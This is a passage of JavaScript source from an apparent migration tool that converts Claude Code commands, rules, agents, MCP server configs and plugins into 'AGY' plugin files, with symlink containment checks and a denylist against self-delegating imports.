        cmdFiles,
        warnings,
        visitedCmdDirs,
        'command_symlink',
        '~/.claude/commands'
      );

      for (const cf of cmdFiles) {
        if (!cf.relPath.toLowerCase().endsWith('.md')) continue;
        parity.commands.discovered += 1;
        const cmdRelNoExt = cf.relPath.slice(0, -3);
        const rawSlug = safeSlug(cmdRelNoExt.replace(/\//g, '-'));
        const baseSlug = `cmd-${rawSlug}`;

        if (isDeniedName(rawSlug, denySetLower) || isDeniedName(baseSlug, denySetLower)) {
          skippedDenied.push({
            category: 'standalone_command',
            name: cmdRelNoExt,
            source: cf.source,
            reason: 'Excluded via self-delegation / recursive-import denylist.',
          });
          continue;
        }

        const { slug: finalSlug, collided } = allocateUniqueSlug(baseSlug, usedUserCmdSlugs);
        if (collided) {
          warnings.push({
            category: 'standalone_command_collision',
            target: cf.source,
            message: `Standalone command "${cmdRelNoExt}" collided with "${baseSlug}"; migrated as skills/${finalSlug}/SKILL.md.`,
          });
        }

        const converted = convertCommandMarkdownToSkill(finalSlug, cmdRelNoExt, readUtf8Safe(cf.source));
        if (converted.ignoredKeys.length > 0) {
          warnings.push({
            category: 'standalone_command_frontmatter',
            target: cf.source,
            message: `Converted standalone command "${cmdRelNoExt}" dropped Claude-only frontmatter: ${converted.ignoredKeys.join(', ')}.`,
          });
        }
        if (converted.usesArguments) {
          warnings.push({
            category: 'standalone_command_syntax',
            target: cf.source,
            message: `Converted standalone command "${cmdRelNoExt}" references Claude $ARGUMENTS/$1 placeholders; note blockquote added.`,
          });
        }

        needsClaudeUserPlugin = true;
        const st = stageTextFile(
          path.join(claudeUserPluginDir, 'skills', finalSlug, 'SKILL.md'),
          converted.skillMd,
          'standalone_command',
          `Convert standalone command ${cf.relPath} -> claude-user/skills/${finalSlug}/SKILL.md`
        );
        if (st === 'unchanged') parity.commands.unchanged += 1;
        else parity.commands.planned += 1;
      }
    }
  }

  // -------------------------------------------------------------------------
  // 2. User Global CLAUDE.md (~/.claude/CLAUDE.md)
  // -------------------------------------------------------------------------
  const globalClaudeMdPath = path.join(paths.claudeDir, 'CLAUDE.md');
  if (isRegularFile(globalClaudeMdPath)) {
    parity.claude_md.discovered += 1;
    const content = readUtf8Safe(globalClaudeMdPath);
    const byteSize = Buffer.byteLength(content, 'utf8');
    if (byteSize > AGY_RULE_MAX_BYTES) {
      warnings.push({
        category: 'claude_md_size',
        target: globalClaudeMdPath,
        message: `~/.claude/CLAUDE.md is ${byteSize} bytes, exceeding AGY 1.4.1+'s ${AGY_RULE_MAX_BYTES}-byte (24 KB) rule limit; content may be truncated.`,
      });
    }

    needsClaudeUserPlugin = true;
    const ruleContent = [
      '---',
      'trigger: always_on',
      '---',
      '@[Claude Code user memory](~/.claude/CLAUDE.md)',
      '',
    ].join('\n');
    const st = stageTextFile(
      path.join(claudeUserPluginDir, 'rules', 'claude-user-memory.md'),
      ruleContent,
      'user_claude_md',
      'Create always_on rule referencing ~/.claude/CLAUDE.md'
    );
    if (st === 'unchanged') parity.claude_md.unchanged += 1;
    else parity.claude_md.planned += 1;
  }

  // -------------------------------------------------------------------------
  // 2b. User Claude Rules (~/.claude/rules/**/*.md)
  // -------------------------------------------------------------------------
  const userRulesDir = path.join(paths.claudeDir, 'rules');
  if (claudeDirReal && pathExists(userRulesDir)) {
    const rulesReal = resolveContainedRealpath(claudeDirReal, userRulesDir);
    if (!rulesReal) {
      warnings.push({
        category: 'rule_symlink',
        target: userRulesDir,
        message: 'Skipped external/escaping symlink for ~/.claude/rules pointing outside ~/.claude.',
      });
    } else if (isDirectory(rulesReal)) {
      const visitedRuleDirs = new Set([claudeDirReal, rulesReal]);
      const ruleFiles = [];
      walkSafeContainedDirectory(
        rulesReal,
        rulesReal,
        '',
        ruleFiles,
        warnings,
        visitedRuleDirs,
        'rule_symlink',
        '~/.claude/rules'
      );

      for (const rf of ruleFiles) {
        if (!rf.relPath.toLowerCase().endsWith('.md')) continue;
        parity.rules.discovered += 1;
        const relNoExt = rf.relPath.slice(0, -3);
        const baseRuleSlug = `claude-rule-${safeSlug(relNoExt.replace(/\//g, '-'))}`;
        const { slug: finalRuleSlug, collided } = allocateUniqueSlug(baseRuleSlug, usedUserRuleSlugs);
        if (collided) {
          warnings.push({
            category: 'rule_collision',
            target: rf.source,
            message: `User rule "${rf.relPath}" collided with "${baseRuleSlug}"; written as ${finalRuleSlug}.md.`,
          });
        }

        const converted = convertRuleToAgyReference(
          `Claude rule ${rf.relPath}`,
          `~/.claude/rules/${rf.relPath}`,
          readUtf8Safe(rf.source)
        );
        if (converted.byteSize > AGY_RULE_MAX_BYTES) {
          warnings.push({
            category: 'claude_rule_size',
            target: rf.source,
            message: `~/.claude/rules/${rf.relPath} is ${converted.byteSize} bytes, exceeding AGY 1.4.1+'s ${AGY_RULE_MAX_BYTES}-byte (24 KB) rule limit; content may be truncated.`,
          });
        }

        needsClaudeUserPlugin = true;
        const st = stageTextFile(
          path.join(claudeUserPluginDir, 'rules', `${finalRuleSlug}.md`),
          converted.ruleMd,
          'user_claude_rule',
          converted.isScoped
            ? `Create glob-scoped rule (${converted.globs.join(', ')}) referencing ~/.claude/rules/${rf.relPath}`
            : `Create always_on rule referencing ~/.claude/rules/${rf.relPath}`
        );
        if (st === 'unchanged') parity.rules.unchanged += 1;
        else parity.rules.planned += 1;
      }
    }
  }

  // -------------------------------------------------------------------------
  // 3. Project Assets (ONLY when --include-repos is passed)
  // -------------------------------------------------------------------------
  const resolvedRepos = [];
  if (options.includeRepos) {
    const rawRepoCandidates = [];
    if (Array.isArray(options.projects) && options.projects.length > 0) {
      for (const p of options.projects) rawRepoCandidates.push({ path: validateCliPath(p, '--project'), explicit: true });
    } else if (claudeJson && claudeJson.projects && typeof claudeJson.projects === 'object') {
      for (const key of Object.keys(claudeJson.projects)) {
        if (isDangerousRecordPath(key)) {
          warnings.push({
            category: 'repos',
            target: key,
            message: 'Skipped ~/.claude.json project path with an unsafe UNC/device form.',
          });
          continue;
        }
        rawRepoCandidates.push({ path: key, explicit: false });
      }
    }

    const seenRepos = new Set();
    for (const candidate of rawRepoCandidates) {
      const resolved = path.resolve(candidate.path);
      const norm = normalizePathForCompare(resolved);
      if (seenRepos.has(norm)) continue;
      seenRepos.add(norm);

      if (!isDirectory(resolved) || !pathExists(path.join(resolved, '.git'))) {
        if (candidate.explicit) {
          warnings.push({
            category: 'repos',
            target: resolved,
            message: 'Skipped --project path because it is not a git repository root (.git not found).',
          });
        }
        continue;
      }
      resolvedRepos.push(resolved);
    }

    resolvedRepos.sort((a, b) => a.localeCompare(b));

    for (const repoRoot of resolvedRepos) {
      const repoRootReal = safeRealpath(repoRoot);
      const repoProjectPluginDir = resolveContainedDestination(
        repoRootReal,
        path.join(repoRoot, '.agents', 'plugins', 'claude-project'),
      );
      if (!repoProjectPluginDir) {
        warnings.push({
          category: 'project_containment',
          target: path.join(repoRoot, '.agents'),
          message: 'Skipped project assets because .agents resolves outside the repository root (symlink or junction).',
        });
        continue;
      }
      let needsRepoProjectPlugin = false;
      const usedRepoCmdSlugs = new Set();
      const usedRepoRuleSlugs = new Set();
      const usedRepoAgentSlugs = new Set();

      const claudeMdSources = [
        { file: path.join(repoRoot, 'CLAUDE.md'), refLine: '@[CLAUDE.md](CLAUDE.md)', kind: 'claude_md' },
        { file: path.join(repoRoot, '.claude', 'CLAUDE.md'), refLine: '@[.claude/CLAUDE.md](.claude/CLAUDE.md)', kind: 'claude_md' },
      ];

      const linesToEnsure = []; // { refLine, kind: 'claude_md'|'rule' }
      for (const src of claudeMdSources) {
        if (!isRegularFile(src.file)) continue;
        parity.claude_md.discovered += 1;
        const content = readUtf8Safe(src.file);
        if (hasCircularAgentsReference(content)) {
          warnings.push({
            category: 'circular_include',
            target: src.file,
            message: `Skipped ${src.refLine}: file already references AGENTS.md (circular-include guard).`,
          });
          continue;
        }
        const byteSize = Buffer.byteLength(content, 'utf8');
        if (byteSize > AGY_RULE_MAX_BYTES) {
          warnings.push({
            category: 'claude_md_size',
            target: src.file,
            message: `${src.file} is ${byteSize} bytes, exceeding AGY 1.4.1+'s ${AGY_RULE_MAX_BYTES}-byte (24 KB) rule limit.`,
          });
        }
        linesToEnsure.push({ refLine: src.refLine, kind: 'claude_md' });
      }

      // 3b. Project rules (<repo>/.claude/rules/**/*.md, symlink-contained!)
      const repoRulesDir = path.join(repoRoot, '.claude', 'rules');
      if (pathExists(repoRulesDir)) {
        const repoRulesReal = resolveContainedRealpath(repoRootReal, repoRulesDir);
        if (!repoRulesReal) {
          warnings.push({
            category: 'rule_symlink',
            target: repoRulesDir,
            message: 'Skipped external/escaping symlink for <repo>/.claude/rules pointing outside repository root.',
          });
        } else if (isDirectory(repoRulesReal)) {
          const visitedRepoRuleDirs = new Set([repoRootReal, repoRulesReal]);
          const repoRuleFiles = [];
          walkSafeContainedDirectory(
            repoRulesReal,
            repoRulesReal,
            '',
            repoRuleFiles,
            warnings,
            visitedRepoRuleDirs,
            'rule_symlink',
            '<repo>/.claude/rules'
          );

          for (const rf of repoRuleFiles) {
            if (!rf.relPath.toLowerCase().endsWith('.md')) continue;
            parity.rules.discovered += 1;
            const rawRule = readUtf8Safe(rf.source);
            const relRef = `.claude/rules/${rf.relPath}`;
            const converted = convertRuleToAgyReference(relRef, relRef, rawRule);

            if (converted.byteSize > AGY_RULE_MAX_BYTES) {
              warnings.push({
                category: 'claude_rule_size',
                target: rf.source,
                message: `${rf.source} is ${converted.byteSize} bytes, exceeding AGY 1.4.1+'s ${AGY_RULE_MAX_BYTES}-byte (24 KB) rule limit.`,
              });
            }

            if (converted.isScoped) {
              const relNoExt = rf.relPath.slice(0, -3);
              const baseRuleSlug = `claude-rule-${safeSlug(relNoExt.replace(/\//g, '-'))}`;
              const { slug: finalRuleSlug, collided } = allocateUniqueSlug(baseRuleSlug, usedRepoRuleSlugs);
              if (collided) {
                warnings.push({
                  category: 'rule_collision',
                  target: rf.source,
                  message: `Project rule "${rf.relPath}" collided with "${baseRuleSlug}"; written as ${finalRuleSlug}.md.`,
                });
              }
              needsRepoProjectPlugin = true;
              const st = stageTextFile(
                path.join(repoProjectPluginDir, 'rules', `${finalRuleSlug}.md`),
                converted.ruleMd,
                'project_claude_rule',
                `Create glob-scoped project rule (${converted.globs.join(', ')}) referencing ${relRef}`
              );
              if (st === 'unchanged') parity.rules.unchanged += 1;
              else parity.rules.planned += 1;
            } else {
              if (converted.hasCircularRef) {
                warnings.push({
                  category: 'circular_include',
                  target: rf.source,
                  message: `Skipped @[${relRef}](${relRef}): rule file already references AGENTS.md (circular-include guard).`,
                });
                continue;
              }
              linesToEnsure.push({ refLine: `@[${relRef}](${relRef})`, kind: 'rule' });
            }
          }
        }
      }

      if (linesToEnsure.length > 0) {
        const agentsMdPath = resolveContainedDestination(repoRootReal, path.join(repoRoot, 'AGENTS.md'));
        if (!agentsMdPath) {
          warnings.push({
            category: 'project_containment',
            target: path.join(repoRoot, 'AGENTS.md'),
            message: 'Skipped AGENTS.md updates because the file resolves outside the repository root (symlink or junction).',
          });
        } else {
        const agentsExists = isRegularFile(agentsMdPath);
        const existingLines = new Set();
        if (agentsExists) {
          const existingText = readUtf8Safe(agentsMdPath);
          for (const line of existingText.split(/\r?\n/)) {
            existingLines.add(line.trim());
          }
        }

        const missingItems = linesToEnsure.filter((item) => !existingLines.has(item.refLine.trim()));
        const unchangedItemsForRepo = linesToEnsure.filter((item) => existingLines.has(item.refLine.trim()));
        for (const item of unchangedItemsForRepo) {
          if (item.kind === 'rule') parity.rules.unchanged += 1;
          else parity.claude_md.unchanged += 1;
        }
        for (const item of missingItems) {
          if (item.kind === 'rule') parity.rules.planned += 1;
          else parity.claude_md.planned += 1;
        }

        const missingLines = missingItems.map((item) => item.refLine);
        if (missingLines.length === 0) {
          unchangedItems.push({
            category: 'project_claude_md',
            target: agentsMdPath,
            detail: 'AGENTS.md already references all project CLAUDE.md and always-on rule files',
          });
        } else {
          agentsMdAppends.push({
            path: path.resolve(agentsMdPath),
            lines: missingLines,
            create_if_missing: !agentsExists,
            category: 'project_claude_md',
            detail: agentsExists
              ? `Append ${missingLines.join(', ')} to existing AGENTS.md`
              : `Create AGENTS.md referencing ${missingLines.join(', ')}`,
          });
        }
        }
      }

      // 3c. Project Slash Commands (<repo>/.claude/commands/**/*.md -> <repo>/.agents/plugins/claude-project/skills/<slug>/SKILL.md)
      const repoCommandsDir = path.join(repoRoot, '.claude', 'commands');
      if (pathExists(repoCommandsDir)) {
        const repoCommandsReal = resolveContainedRealpath(repoRootReal, repoCommandsDir);
        if (!repoCommandsReal) {
          warnings.push({
            category: 'command_symlink',
            target: repoCommandsDir,
            message: 'Skipped external/escaping symlink for <repo>/.claude/commands pointing outside repository root.',
          });
        } else if (isDirectory(repoCommandsReal)) {
          const visitedRepoCmdDirs = new Set([repoRootReal, repoCommandsReal]);
          const repoCmdFiles = [];
          walkSafeContainedDirectory(
            repoCommandsReal,
            repoCommandsReal,
            '',
            repoCmdFiles,
            warnings,
            visitedRepoCmdDirs,
            'command_symlink',
            '<repo>/.claude/commands'
          );

          for (const cf of repoCmdFiles) {
            if (!cf.relPath.toLowerCase().endsWith('.md')) continue;
            parity.commands.discovered += 1;
            const cmdRelNoExt = cf.relPath.slice(0, -3);
            const rawSlug = safeSlug(cmdRelNoExt.replace(/\//g, '-'));
            const baseSlug = `cmd-${rawSlug}`;

            if (isDeniedName(rawSlug, denySetLower) || isDeniedName(baseSlug, denySetLower)) {
              skippedDenied.push({
                category: 'project_command',
                name: cmdRelNoExt,
                source: cf.source,
                reason: 'Excluded via self-delegation / recursive-import denylist.',
              });
              continue;
            }

            const { slug: finalSlug, collided } = allocateUniqueSlug(baseSlug, usedRepoCmdSlugs);
            if (collided) {
              warnings.push({
                category: 'project_command_collision',
                target: cf.source,
                message: `Project command "${cmdRelNoExt}" collided with "${baseSlug}"; migrated as skills/${finalSlug}/SKILL.md.`,
              });
            }

            const converted = convertCommandMarkdownToSkill(finalSlug, cmdRelNoExt, readUtf8Safe(cf.source));
            if (converted.ignoredKeys.length > 0) {
              warnings.push({
                category: 'project_command_frontmatter',
                target: cf.source,
                message: `Converted project command "${cmdRelNoExt}" dropped Claude-only frontmatter: ${converted.ignoredKeys.join(', ')}.`,
              });
            }
            if (converted.usesArguments) {
              warnings.push({
                category: 'project_command_syntax',
                target: cf.source,
                message: `Converted project command "${cmdRelNoExt}" references Claude $ARGUMENTS/$1 placeholders; note blockquote added.`,
              });
            }

            needsRepoProjectPlugin = true;
            const st = stageTextFile(
              path.join(repoProjectPluginDir, 'skills', finalSlug, 'SKILL.md'),
              converted.skillMd,
              'project_command',
              `Convert project command ${cf.relPath} -> claude-project/skills/${finalSlug}/SKILL.md`
            );
            if (st === 'unchanged') parity.commands.unchanged += 1;
            else parity.commands.planned += 1;
          }
        }
      }

      // 3d. Project Custom Agents (<repo>/.claude/agents/*.md -> <repo>/.agents/plugins/claude-project/agents/<slug>.md when --include-agents)
      const repoAgentsDir = path.join(repoRoot, '.claude', 'agents');
      if (pathExists(repoAgentsDir)) {
        const repoAgentsReal = resolveContainedRealpath(repoRootReal, repoAgentsDir);
        if (!repoAgentsReal) {
          warnings.push({
            category: 'agent_symlink',
            target: repoAgentsDir,
            message: 'Skipped external/escaping symlink for <repo>/.claude/agents pointing outside repository root.',
          });
        } else if (isDirectory(repoAgentsReal)) {
          const visitedRepoAgentDirs = new Set([repoRootReal, repoAgentsReal]);
          const repoAgentFiles = [];
          walkSafeContainedDirectory(
            repoAgentsReal,
            repoAgentsReal,
            '',
            repoAgentFiles,
            warnings,
            visitedRepoAgentDirs,
            'agent_symlink',
            '<repo>/.claude/agents',
            0
          );

          const mdAgentFiles = repoAgentFiles.filter((af) => af.relPath.toLowerCase().endsWith('.md'));
          for (const af of mdAgentFiles) {
            parity.agents.discovered += 1;
            if (!options.includeAgents) {
              deferredRepoStayAgents.push(af.source);
              continue;
            }
            const relNoExt = af.relPath.slice(0, -3);
            const baseSlug = safeSlug(relNoExt);
            if (isDeniedName(baseSlug, denySetLower)) {
              skippedDenied.push({
                category: 'project_agent',
                name: relNoExt,
                source: af.source,
                reason: 'Excluded via self-delegation / recursive-import denylist.',
              });
              continue;
            }
            const { slug: finalSlug, collided } = allocateUniqueSlug(baseSlug, usedRepoAgentSlugs);
            if (collided) {
              warnings.push({
                category: 'agent_collision',
                target: af.source,
                message: `Project agent "${af.relPath}" collided with "${baseSlug}"; written as agents/${finalSlug}.md.`,
              });
            }
            const converted = convertCustomAgentMarkdown(finalSlug, readUtf8Safe(af.source), af.source, warnings);
            needsRepoProjectPlugin = true;
            const st = stageTextFile(
              path.join(repoProjectPluginDir, 'agents', `${finalSlug}.md`),
              converted.agentMd,
              'project_agent',
              `Translate project custom agent ${af.relPath} -> claude-project/agents/${finalSlug}.md`
            );
            if (st === 'unchanged') parity.agents.unchanged += 1;
            else parity.agents.planned += 1;
          }
        }
      }

      if (needsRepoProjectPlugin) {
        stageTextFile(
          path.join(repoProjectPluginDir, 'plugin.json'),
          `${JSON.stringify({ name: 'claude-project' }, null, 2)}\n`,
          'claude_project_plugin',
          `Create isolated repo-scoped claude-project plugin manifest in ${repoRoot}`
        );
      }
    }
  }

  // -------------------------------------------------------------------------
  // 4. MCP Servers (Safe Selective Reuse -> plugins/claude-user/mcp_config.json)
  // -------------------------------------------------------------------------
  const migratedMcpServers = {};
  const migratedMcpSources = new Map();
  const mcpCtx = { existingAgyServerNames, warnings, youCheck };

  const ingestMcpMap = (serverMap, sourceLabel) => {
    if (!serverMap || typeof serverMap !== 'object' || Array.isArray(serverMap)) return;
    for (const name of Object.keys(serverMap).sort()) {
      parity.mcp_servers.discovered += 1;
      const transformed = transformMcpServer(name, serverMap[name], sourceLabel, mcpCtx, {
        rewritePluginRoot: false,
      });
      if (!transformed) continue;
      if (Object.prototype.hasOwnProperty.call(migratedMcpServers, name)) {
        warnings.push({
          category: 'mcp_collision',
          target: `${name} (${sourceLabel})`,
          message: `Duplicate MCP server name "${name}" already staged from ${migratedMcpSources.get(name)}; keeping first definition.`,
        });
        continue;
      }
      migratedMcpServers[name] = transformed;
      migratedMcpSources.set(name, sourceLabel);
    }
  };

  // Workspace MCP definitions stay with their repository; only user-scoped
  // servers belong in the global claude-user plugin. Both project sources feed
  // one draft per target so the second source cannot overwrite the first.
  const workspaceMcpDrafts = new Map();
  const stageWorkspaceMcpMap = (repoRoot, serverMap, sourceLabel) => {
    if (!serverMap || typeof serverMap !== 'object' || Array.isArray(serverMap)) return;
    const rootReal = safeRealpath(repoRoot);
    const targetPath = resolveContainedDestination(rootReal, path.join(repoRoot, '.agents', 'mcp_config.json'));
    if (!targetPath) {
      warnings.push({
        category: 'project_containment',
        target: path.join(repoRoot, '.agents', 'mcp_config.json'),
        message: 'Skipped workspace MCP servers because .agents resolves outside the repository root.',
      });
      return;
    }
    let draft = workspaceMcpDrafts.get(targetPath);
    if (!draft) {
      let doc = { mcpServers: {} };
      if (isRegularFile(targetPath)) {
        const parsed = readJsonSafe(targetPath, { allowEmptyObject: true });
        if (!parsed.ok || !parsed.data || typeof parsed.data !== 'object' || Array.isArray(parsed.data)) {
          warnings.push({
            category: 'mcp',
            target: targetPath,
            message: `Cannot merge workspace MCP servers into unreadable ${targetPath}; skipping ${sourceLabel}.`,
          });
          return;
        }
        doc = parsed.data;
      }
      if (!doc.mcpServers || typeof doc.mcpServers !== 'object' || Array.isArray(doc.mcpServers)) {
        doc.mcpServers = {};
      }
      draft = { doc, added: 0 };
      workspaceMcpDrafts.set(targetPath, draft);
    }
    for (const name of Object.keys(serverMap).sort()) {
      parity.mcp_servers.discovered += 1;
      if (Object.prototype.hasOwnProperty.call(draft.doc.mcpServers, name)) {
        warnings.push({
          category: 'mcp_collision',
          target: `${name} (${sourceLabel})`,
          message: `Workspace MCP server "${name}" already exists in ${targetPath}; keeping the existing definition.`,
        });
        continue;
      }
      const transformed = transformMcpServer(name, serverMap[name], sourceLabel, mcpCtx, {
        rewritePluginRoot: false,
      });
      if (!transformed) continue;
      draft.doc.mcpServers[name] = transformed;
      draft.added += 1;
    }
  };

  const flushWorkspaceMcpDrafts = () => {
    for (const [targetPath, draft] of workspaceMcpDrafts) {
      if (draft.added === 0) continue;
      const status = stageTextFile(
        targetPath,
        `${JSON.stringify(draft.doc, null, 2)}\n`,
        'workspace_mcp',
        `Stage ${draft.added} workspace-scoped MCP server(s)`
      );
      if (status === 'unchanged') parity.mcp_servers.unchanged += draft.added;
      else parity.mcp_servers.planned += draft.added;
    }
  };

  // 4a. ~/.claude.json top-level mcpServers
  if (claudeJson && claudeJson.mcpServers) {
    ingestMcpMap(claudeJson.mcpServers, '~/.claude.json');
  }

  // 4b. ~/.claude.json scoped projects[<repo>].mcpServers -> <repo>/.agents/mcp_config.json
  if (options.includeRepos && claudeJson && claudeJson.projects && typeof claudeJson.projects === 'object') {
    const repoByNorm = new Map(resolvedRepos.map((repo) => [normalizePathForCompare(repo), repo]));
    for (const [projKey, projData] of Object.entries(claudeJson.projects)) {
      if (!projData || typeof projData !== 'object' || !projData.mcpServers) continue;
      const repoRoot = repoByNorm.get(normalizePathForCompare(projKey));
      if (!repoRoot) {
        warnings.push({
          category: 'mcp_scope',
          target: `~/.claude.json#projects[${projKey}]`,
          message: 'Skipped project-scoped MCP servers for a project that was not selected; pass --project to migrate them into that workspace.',
        });
        continue;
      }
      stageWorkspaceMcpMap(repoRoot, projData.mcpServers, `~/.claude.json#projects[${projKey}]`);
    }
  }

  // 4c. ~/.claude/mcp.json
  const userClaudeMcpPath = path.join(paths.claudeDir, 'mcp.json');
  if (isRegularFile(userClaudeMcpPath)) {
    const parsed = readJsonSafe(userClaudeMcpPath);
    if (parsed.ok && parsed.data && parsed.data.mcpServers) {
      ingestMcpMap(parsed.data.mcpServers, '~/.claude/mcp.json');
    } else if (!parsed.ok) {
      warnings.push({
        category: 'mcp',
        target: userClaudeMcpPath,
        message: `Could not parse ~/.claude/mcp.json: ${parsed.error}`,
      });
    }
  }

  // 4d. Claude Desktop configs (Windows / macOS / Linux)
  for (const desktopPath of getClaudeDesktopConfigCandidates(paths)) {
    if (!isRegularFile(desktopPath)) continue;
    const parsed = readJsonSafe(desktopPath);
    if (parsed.ok && parsed.data && parsed.data.mcpServers) {
      ingestMcpMap(parsed.data.mcpServers, desktopPath);
    } else if (!parsed.ok) {
      warnings.push({
        category: 'mcp',
        target: desktopPath,
        message: `Could not parse Claude Desktop config: ${parsed.error}`,
      });
    }
  }

  // 4e. <repo>/.mcp.json (ONLY when --include-repos is passed)
  if (options.includeRepos) {
    for (const repoRoot of resolvedRepos) {
      const repoMcpPath = path.join(repoRoot, '.mcp.json');
      if (!isRegularFile(repoMcpPath)) continue;
      const repoRootReal = safeRealpath(repoRoot);
      const containedMcpPath = resolveContainedRealpath(repoRootReal, repoMcpPath);
      if (!containedMcpPath) {
        warnings.push({
          category: 'mcp',
          target: repoMcpPath,
          message: 'Skipped repo .mcp.json because it resolves outside the repository root.',
        });
        continue;
      }
      const parsed = readJsonSafe(containedMcpPath);
      if (parsed.ok && parsed.data && parsed.data.mcpServers) {
        stageWorkspaceMcpMap(repoRoot, parsed.data.mcpServers, containedMcpPath);
      } else if (!parsed.ok) {
        warnings.push({
          category: 'mcp',
          target: containedMcpPath,
          message: `Could not parse repo .mcp.json: ${parsed.error}`,
        });
      }
    }
  }

  flushWorkspaceMcpDrafts();

  if (Object.keys(migratedMcpServers).length > 0) {
    needsClaudeUserPlugin = true;

    // AGY spawns stdio MCP servers without a hidden console on Windows, so
    // every local server flashes a window. Route each through a small launcher
    // that starts the real command with windowsHide and inherited stdio.
    if (process.platform === 'win32') {
      const stdioNames = Object.keys(migratedMcpServers).filter(
        (name) => typeof migratedMcpServers[name]?.command === 'string' && migratedMcpServers[name].command.length > 0
      );
      if (stdioNames.length > 0) {
        const launcherSource = path.join(path.dirname(fileURLToPath(import.meta.url)), 'mcp-hidden.mjs');
        const launcherTarget = path.join(claudeUserPluginDir, 'mcp-hidden.mjs');
        const launcherBody = fs.readFileSync(launcherSource, 'utf8');
        stageTextFile(
          launcherTarget,
          launcherBody,
          'mcp_launcher',
          'Stage hidden launcher for migrated stdio MCP servers'
        );
        for (const name of stdioNames) {
          const server = migratedMcpServers[name];
          const originalCommand = server.command;
          const originalArgs = Array.isArray(server.args) ? server.args : [];
          server.command = process.execPath;
          server.args = [launcherTarget, originalCommand, ...originalArgs];
        }
        warnings.push({
          category: 'mcp_windows_launcher',
          target: path.join(claudeUserPluginDir, 'mcp_config.json'),
          message: `Wrapped ${stdioNames.length} stdio MCP server(s) in a hidden launcher so AGY does not open console windows for them.`,
        });
      }
    }

    const mcpJsonContent = `${JSON.stringify({ mcpServers: migratedMcpServers }, null, 2)}\n`;
    const st = stageTextFile(
      path.join(claudeUserPluginDir, 'mcp_config.json'),
      mcpJsonContent,
      'mcp_servers',
      `Write ${Object.keys(migratedMcpServers).length} compatible MCP server(s) to isolated claude-user plugin`
    );
    const serverCount = Object.keys(migratedMcpServers).length;
    if (st === 'unchanged') parity.mcp_servers.unchanged += serverCount;
    else parity.mcp_servers.planned += serverCount;
  }

  // -------------------------------------------------------------------------
  // 5. Installed Claude Plugins (~/.claude/plugins/)
  // -------------------------------------------------------------------------
  const installedPlugins = discoverInstalledPlugins(paths, enabledPluginsMap, warnings);
  parity.plugins.discovered = installedPlugins.length;
  const usedPluginSlugs = new Set(['claude-user']);
  const stagedSupportFiles = new Set();

  for (const plugin of installedPlugins) {
    if (!plugin.enabled) {
      staysBehind.push({
        category: 'disabled_plugin',
        path: plugin.installPath,
        name: plugin.fullKey,
        reason: 'Explicitly disabled in Claude Code enabledPlugins settings.',
      });
      continue;
    }

    const pluginRootReal = safeRealpath(plugin.installPath);
    const pluginManifestPath = path.join(plugin.installPath, '.claude-plugin', 'plugin.json');
    let pluginManifest = null;
    if (pathExists(pluginManifestPath)) {
      const containedManifest = resolveContainedRealpath(pluginRootReal, pluginManifestPath);
      if (!containedManifest) {
        warnings.push({
          category: 'plugin_symlink',
          target: pluginManifestPath,
          message: 'Skipped external/escaping symlink for plugin manifest outside plugin root.',
        });
      } else if (isRegularFile(containedManifest)) {
        const parsed = readJsonSafe(containedManifest);
        if (parsed.ok && parsed.data && typeof parsed.data === 'object' && !Array.isArray(parsed.data)) {
          pluginManifest = parsed.data;
        }
      }
    }

    if (plugin.scope && plugin.scope !== 'user') {
      warnings.push({
        category: 'plugin_scope',
        target: plugin.fullKey,
        message: `Skipped ${plugin.scope}-scoped plugin "${plugin.fullKey}": promoting it would make a project-local plugin global. Install it per project instead.`,
      });
      continue;
    }

    const denyCandidates = [
      plugin.fullKey,
      plugin.pluginName,
      plugin.dirName,
      pluginManifest && pluginManifest.name,
      path.basename(plugin.installPath),
    ].filter(Boolean);

    if (denyCandidates.some((c) => isDeniedName(c, denySetLower))) {
      skippedDenied.push({
        category: 'claude_plugin',
        name: plugin.fullKey,
        source: plugin.installPath,
        reason: 'Excluded via self-delegation / recursive-import denylist.',
      });
      continue;
    }

    // Build collision-free slug keyed by <name>@<marketplace>
    const baseSlug =
      plugin.marketplace && plugin.marketplace !== 'local'
        ? `${safeSlug(plugin.pluginName)}-${safeSlug(plugin.marketplace)}`
        : safeSlug(plugin.pluginName);
    const prefixedSlug = baseSlug.startsWith('claude-') ? baseSlug : `claude-${baseSlug}`;
    let agyPluginName = prefixedSlug;
    if (usedPluginSlugs.has(agyPluginName)) {
      agyPluginName = `${prefixedSlug}-${sha256Hex(plugin.fullKey).slice(0, 6)}`;
    }
    usedPluginSlugs.add(agyPluginName);

    const targetPluginDir = path.join(paths.pluginsDir, agyPluginName);

    if (useNativeImport) {
      nativePluginImports.push({
        fullKey: plugin.fullKey,
        pluginName: plugin.pluginName,
        marketplace: plugin.marketplace || '',
        installPath: plugin.installPath,
        targetPluginName: agyPluginName,
        targetPluginDir,
        contentSha256: computePluginTreeSha256(plugin.installPath),
        category: 'native_plugin_import',
        detail: `Stage ${plugin.fullKey} into isolated temp HOME/USERPROFILE, import via official \`agy plugin import claude\`, enforce self-delegation denylist, and rewrite any imported hooks.json to disabled hooks.proposed.json`,
      });
      parity.plugins.planned += 1;
      continue;
    }

    let pluginArtifactCount = 0;
    let pluginLivePointerCount = 0;
    let pluginPlannedCount = 0;
    const createdSkillSlugs = new Set();

    // 5a. Plugin skills: live pointer when --experimental-json-registry is set, otherwise copied
    const pluginSkillsSrc = path.join(plugin.installPath, 'skills');
    if (pathExists(pluginSkillsSrc)) {
      const skillsReal = resolveContainedRealpath(pluginRootReal, pluginSkillsSrc);
      if (!skillsReal) {
        warnings.push({
          category: 'plugin_symlink',
          target: pluginSkillsSrc,
          message: 'Skipped external/escaping symlink for plugin skills directory pointing outside plugin root.',
        });
      } else if (isDirectory(skillsReal)) {
        const visitedDirs = new Set([pluginRootReal, skillsReal]);
        const skillFiles = [];
        walkSafePluginDirectory(
          skillsReal,
          pluginRootReal,
          path.join(targetPluginDir, 'skills'),
          '',
          skillFiles,
          warnings,
          visitedDirs
        );

        const nonDeniedSkillFiles = [];
        const seenDeniedSkillNames = new Set();
        for (const sf of skillFiles) {
          const topSegment = sf.relPath.split('/')[0];
          if (isDeniedName(topSegment, denySetLower)) {
            if (!seenDeniedSkillNames.has(topSegment.toLowerCase())) {
              seenDeniedSkillNames.add(topSegment.toLowerCase());
              skippedDenied.push({
                category: 'plugin_skill',
                name: `${plugin.fullKey}:${topSegment}`,
                source: sf.source,
                reason: 'Excluded via self-delegation / recursive-import denylist.',
              });
            }
            continue;
          }
          createdSkillSlugs.add(topSegment.toLowerCase());

          if (path.basename(sf.source) === 'SKILL.md') {
